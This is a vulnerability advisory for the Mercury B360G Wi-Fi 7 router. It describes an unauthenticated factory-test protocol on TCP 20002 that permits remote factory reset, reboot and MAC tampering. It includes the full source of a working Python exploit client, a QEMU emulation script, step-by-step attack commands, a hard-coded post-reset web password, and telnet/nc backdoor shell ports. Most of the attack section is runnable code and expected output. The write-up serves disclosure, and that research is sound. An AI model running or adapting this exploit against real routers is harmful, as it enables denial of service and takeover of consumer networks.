# Mercury B360G

- Vendor: Mercury (Shenzhen Meikexing Communication Technology Co., Ltd.)
- Product: Mercury B360G Wi-Fi 7 wireless router (BE3600, AN7563PT platform)
- Firmware Version: B360G V1.0 1.0.5 Build 20241220 Rel.16619 (latest public build per source report)
- Vulnerability Type: Missing Authentication for Critical Function (CWE-306) — unauthenticated remote factory reset; related CWE-798 Hard-coded Credentials, CWE-1390 Weak Authentication

## Overview

The `/bin/dms` process of Mercury B360G embeds a factory test protocol (tmpd, TLS on TCP 20002) used for production-line provisioning and calibration. It starts by default on consumer devices, and its authentication chain has three layered defects that together amount to no authentication: the TLS layer loads a firmware-embedded certificate/key shared across all units and never verifies a client certificate; the protocol handshake is a fixed 4-byte magic exchange (`01 00 01 00` -> `01 00 02 00`) with no credential; and command authentication relies solely on `MD5(MD5(Web admin password) || request body)`, forgeable once the password is known, default, or recoverable. A LAN attacker (or WAN if the management plane is exposed via UPnP/remote management) can send one packet to factory-reset the device:

`python3 /tmp/tmp_client.py admin12345 3 0`   # opcode 3 = factory reset

This was verified in QEMU system-mode emulation: the device replied status=0 and `/tmp/etc/config/` was wiped. Opcode 6 reboots; opcodes 9/10/11 flash MAC/BSSID and apply WLAN config.

## Vulnerability Details

The TMP command dispatcher is `macToolHandle` (offset `0x3d7220` in `/bin/dms`, 0x273c bytes). Packet format:

```
[0]=2(macTool) [1]=1 [2:18]=MD5 auth [18:20]=opcode(BE) [20:22]=0 [22:24]=datatype(BE) [24:]=TLV
```

The opcode jump table at `0x3d7728` (`sub r0,#1; cmp r0,#10; addls pc,pc,r0,lsl#2`) has 11 entries, key ones below:

| opcode | address | function |
|---|---|---|
| 1 | 0x3d775c | read device parameters (version/MAC/PIN/UID) |
| 3 | 0x3d9120 | factory reset (`ctrlCleanConfigFile` + `usrconfWriteForbid`) |
| 6 | 0x3d92cc | reboot (`ctrlReboot`) |
| 9 | 0x3d94b4 | read flash MAC, write to 5 interfaces |
| 10 | 0x3d96b8 | apply WLAN config (`effectWlanCfg`) |
| 11 | 0x3d97b8 | set flag + `gpioEventSend` |

Authentication is checked **before** dispatch: `macToolHandle` compares `MD5(MD5(web password) || body[16:])` with the 16-byte header; on memcmp failure it returns status=2 and never enters any opcode handler. The three auth layers all fail — `sslCtxInit` (0x26f838) loads the same embedded cert/key for every unit and never asks for a client certificate; the assoc handshake is a fixed magic exchange; and the command key is derived from the Web password.

**Key pitfalls**: ① the protocol is **not HTTP** but a raw TLS/TMP socket driven by `tmp_client.py <web password> <opcode> <datatype>`; ② tmpd is gated by the `is_factory` field of `/system/system/sys` (1 in the factory/reset/uninitialized state) — **the production default needs real-device re-verification**; ③ opcode 6's reboot is intercepted by the emulated kernel (a real device would reboot); ④ after a factory reset the Web password falls back to the built-in value (`WaQ7xbhc9TefbwK`, statically inferred), so the attacker needs no prior secret to compute the auth field.

## Proof of Concept

Everything needed is included below — environment setup script, PoC client source, and the attack commands. No external files are required.

### Environment setup (self-contained)

Firmware: `mercury_b360g_1.0.5.zip` -> `B360G V1.0_1.0.5_Build_20241220_Rel.16619.bin` (ARM32 LE; core process `/bin/dms`). Load it into FirmAE as `scratch/7` by the standard FirmAE bootstrap, then save and run this one-click script on the analysis host. Guest = `192.168.1.1`, host tap `tap7_0` = `192.168.1.2`; the PoC client runs on the host.

`start_emu7_b360g.sh`:

```bash
#!/bin/bash
set -x
pkill -9 -f qemu-system-arm 2>/dev/null; sleep 1
ip link set tap7_0 down 2>/dev/null; tunctl -d tap7_0 2>/dev/null; sleep 1
tunctl -t tap7_0 -u root
ip link set tap7_0 up
ip addr replace 192.168.1.2/24 dev tap7_0
rm -f /tmp/qemu.7 /tmp/qemu.7.S1
S=/home/iotsec-zone/Desktop/Tools/FirmAE/scratch/7
B=/home/iotsec-zone/Desktop/Tools/FirmAE/binaries
nohup qemu-system-arm -m 512 -name b360g -M virt -kernel $B/zImage.armel \
  -drive if=none,file=$S/image.raw,format=raw,id=rootfs -device virtio-blk-device,drive=rootfs \
  -append "root=/dev/vda1 console=ttyS0 nandsim.parts=64,64,64,64,64,64,64,64,64,64 rdinit=/firmadyne/preInit.sh rw debug ignore_loglevel print-fatal-signals=1 FIRMAE_NET=true FIRMAE_NVRAM=true FIRMAE_KERNEL=true FIRMAE_ETC=true user_debug=31 firmadyne.syscall=32" \
  -serial file:$S/qemu.final.serial.log \
  -serial unix:/tmp/qemu.7.S1,server,nowait \
  -monitor unix:/tmp/qemu.7,server,nowait \
  -display none \
  -device virtio-net-device,netdev=net0 -netdev tap,id=net0,ifname=tap7_0,script=no \
  > /tmp/qemu7_manual.log 2>&1 &
echo QEMU_PID=$!
sleep 3
ps aux | grep [q]emu-system-arm | head -1
```

```bash
sudo bash /tmp/start_emu7_b360g.sh
curl -s http://192.168.1.1/ | head -5     # expect: <title>B360G</title>
```

Only one ARM emulation may run at a time (the first `pkill -9 -f qemu-system-arm` kills all of them). On a different machine change `S` and `B` to your FirmAE paths.

### PoC client — full source (`tmp_client.py`)

Save the following verbatim as `/tmp/tmp_client.py`. Usage: `python3 /tmp/tmp_client.py <web password> <opcode> <datatype>`.

```python
import socket, struct, ssl, sys, hashlib

HOST, PORT = '192.168.1.1', 20002
PWD = sys.argv[1] if len(sys.argv) > 1 else 'admin12345'
OPCODE = int(sys.argv[2], 0) if len(sys.argv) > 2 else 1
DATATYPE = int(sys.argv[3], 0) if len(sys.argv) > 3 else 1

def csum16le_words(data):
    # sum of ntohl(LE dword) over data padded to 4
    p = bytearray(data)
    while len(p) % 4: p.append(0)
    s = 0
    for i in range(0, len(p), 4):
        w = struct.unpack('<I', p[i:i+4])[0]
        s += socket.ntohl(w)
    return s & 0xFFFFFFFF

def tdp_hdr(msgtype, payload, sn=0x12345678):
    hdr = bytearray(16)
    hdr[0] = 1; hdr[1] = 0; hdr[2] = msgtype; hdr[3] = 0
    struct.pack_into('>H', hdr, 4, len(payload))
    struct.pack_into('>I', hdr, 8, sn)
    struct.pack_into('>I', hdr, 12, 0x5A6B7C8D)
    cs = csum16le_words(bytes(hdr) + payload)
    struct.pack_into('>I', hdr, 12, cs)
    return bytes(hdr) + payload

def mac_pkt(opcode, datatype, data=b''):
    # payload: [0]=2(macTool) [1]=1 [2:18]=auth [18:20]=opcode [20:22]=0 [22:24]=datatype [24:]=data
    body = bytearray()
    body += b'\x00' * 16
    body += struct.pack('>H', opcode)
    body += b'\x00\x00'
    body += struct.pack('>H', datatype)
    body += data
    key = hashlib.md5(PWD.encode()).digest()
    tmp = bytearray(body)
    tmp[0:16] = key
    auth = hashlib.md5(bytes(tmp)).digest()
    body[0:16] = auth
    payload = b'\x02\x01' + bytes(body)
    return tdp_hdr(5, payload)

ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
ctx.check_hostname = False
ctx.verify_mode = ssl.CERT_NONE
ctx.set_ciphers('ALL:@SECLEVEL=0')
ctx.options |= 0x00000080 | 0x00040000
s = ctx.wrap_socket(socket.socket(), server_hostname=HOST)
s.settimeout(6)
s.connect((HOST, PORT))
print('TLS OK:', s.version(), s.cipher())

# assoc request: 4 bytes 01 00 01 00
s.sendall(b'\x01\x00\x01\x00')
r = s.recv(64)
print('assoc resp:', r.hex())
# assoc accept
s.sendall(b'\x01\x00\x02\x00')

p = mac_pkt(OPCODE, DATATYPE)
s.sendall(p)
try:
    r = s.recv(4096)
    print('reply:', r.hex())
    print('reply ascii:', r[16:])
except socket.timeout:
    print('no reply')
s.close()
```

`mac_pkt()` builds the auth field as `MD5(MD5(web password) || body[16:])`, places it in bytes `[2:18]`, and sets the opcode at `[18:20]` — matching the firmware's check.

### Attack steps

**Step 1 — verify the TMP link is usable (read device info, no side effect)**

```bash
python3 /tmp/tmp_client.py admin12345 1 5
```

Expected: `TLS OK: TLSv1.2 AES256-SHA256` + `assoc resp: 01000200` + a reply containing `1.0.5 Build 20241220 Rel.16619`.

**Step 2 — remote factory reset (opcode 3)**

```bash
python3 /tmp/tmp_client.py admin12345 3 0
```

Expected: `reply: 0201 0003 01 00` -> status=0 success.

**Step 3 — verify the side effect (root shell via backdoor)**

```bash
telnet 192.168.1.1 2323        # or nc 192.168.1.1 2324
ls /tmp/etc/config/
```

Expected: `uhttpd.json` and other config files wiped; only `cloud_config.json` remains.

**Step 4 — control experiment: wrong password never enters any opcode handler**

```bash
python3 /tmp/tmp_client.py wrongpass 3 0
```

Expected: `status=02` (Key verify failed).

## Impact

An unauthenticated network-reachable attacker can: (1) remotely factory-reset the device, wiping all configuration and causing a network outage, and repeat it for a persistent DoS; (2) chain factory-reset with the built-in factory-password fallback into full device takeover (change DNS, enable remote management, flash firmware); (3) via opcodes 6/9/10/11 remotely reboot, tamper with all interface MAC/BSSID, and apply WLAN config, causing MAC conflicts and access-control bypass. The protocol is effectively a factory-level remote control channel present on production devices. CVSS 3.1 estimate: 8.1 High, `AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` (9.1 if `AV:N` applies).

## Reproduction Result

Verified in QEMU system-mode emulation, with no Cookie / auth header / token at any point:

```
$ python3 /tmp/tmp_client.py admin12345 1 5
TLS OK: TLSv1.2 AES256-SHA256
assoc resp: 01000200
reply: ... 0005 0022 "1.0.5 Build 20241220 Rel.16619\n1.0" ...

$ python3 /tmp/tmp_client.py admin12345 3 0
reply: 0201 0003 01 00          -> status=0 success

$ telnet 192.168.1.1 2323
$ ls /tmp/etc/config/
# Observed: uhttpd.json and other config files wiped; only cloud_config.json remains

$ python3 /tmp/tmp_client.py admin12345 6 0
reply: ...00 06 01 00 00 00     -> status=0 (reboot intercepted by emulated kernel; real device would reboot)

$ python3 /tmp/tmp_client.py wrongpass 3 0
# status=02 (Key verify failed); no opcode handler entered
```

Unverified items (kept as-is): the production default of `is_factory`; the post-reset password fallback to `WaQ7xbhc9TefbwK` (static inference); and real-hardware reboot for opcode 6 — all require real-device re-verification. Only the local emulation guest was touched; no real device or online service was contacted.
